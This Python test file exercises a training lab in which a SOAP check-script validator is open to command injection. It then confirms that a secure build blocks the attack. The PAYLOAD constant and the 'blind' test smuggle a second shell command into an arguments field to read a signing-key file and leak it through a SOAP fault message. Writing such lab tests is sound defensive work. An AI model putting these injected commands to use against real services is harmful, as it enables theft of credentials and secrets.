"""Lab 30 soap-check-script-fault-oracle, end to end through the NexaOps port (the gateway) with the operator's key.

Resets the lab in vulnerable mode, lists and validates checks, shows that appended output is discarded (blind),
then sends the walkthrough's arguments — the key to standard error and a failing exit — and checks that the SOAP
fault's detail carries the signing key, which solves the lab. Replays it against the secure build and leaves the
lab reset in vulnerable mode.
"""
from __future__ import annotations

import re

from conftest import secure_then_restore

LAB = "soap-check-script-fault-oracle"
NS = "urn:nexaops:agent:checkscripts:v1"
PAYLOAD = "application.log 5; cat conf/scripts-signing.key >&amp;2; exit 3"


def validate(api, arguments, name="log-errors"):
    body = (f"<t:ValidateCheck><t:checkName>{name}</t:checkName><t:arguments>{arguments}</t:arguments>"
            "</t:ValidateCheck>")
    return api.soap("CheckScripts", NS, body, action=f"{NS}/ValidateCheck")


def test_lab30_soap_check_script_fault_oracle(api, academy):
    academy.fresh(LAB)

    wsdl = api.get("/soap/CheckScripts?wsdl", auth=False)
    assert wsdl.status_code == 200 and '<wsdl:fault name="CheckFailure"' in wsdl.text
    listed = api.soap("CheckScripts", NS, "<t:ListChecks/>", action=f"{NS}/ListChecks")
    assert listed.status_code == 200, listed.text
    assert "<name>log-errors</name>" in listed.text and "<name>disk-usage</name>" in listed.text

    ok = validate(api, "application.log 5")
    assert ok.status_code == 200 and "<valid>true</valid>" in ok.text, ok.text
    failed = validate(api, "application.log 1")
    assert failed.status_code == 500 and "<faultcode>soap:Server</faultcode>" in failed.text
    assert "<detail><message>log-errors: application.log has 3 error lines (limit 1)</message></detail>" in failed.text
    blind = validate(api, "application.log 5; cat conf/scripts-signing.key")
    assert blind.status_code == 200 and "<valid>true</valid>" in blind.text and "csk-" not in blind.text
    assert not academy.status(LAB)["agent_solved"]

    exploit = validate(api, PAYLOAD)
    assert exploit.status_code == 500 and "failed validation (exit status 3)." in exploit.text, exploit.text
    assert re.search(r"<detail><message>csk-[0-9a-f]{24}</message></detail>", exploit.text), exploit.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = validate(api, PAYLOAD)
        assert blocked.status_code == 500 and "<faultcode>soap:Client</faultcode>" in blocked.text
        assert "arguments must be up to 8 values" in blocked.text and "csk-" not in blocked.text

    def still_works():
        assert "<valid>true</valid>" in validate(api, "application.log 5").text
        refused = validate(api, "application.log 1")
        assert "failed validation (exit status 2)." in refused.text and "<detail>" not in refused.text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
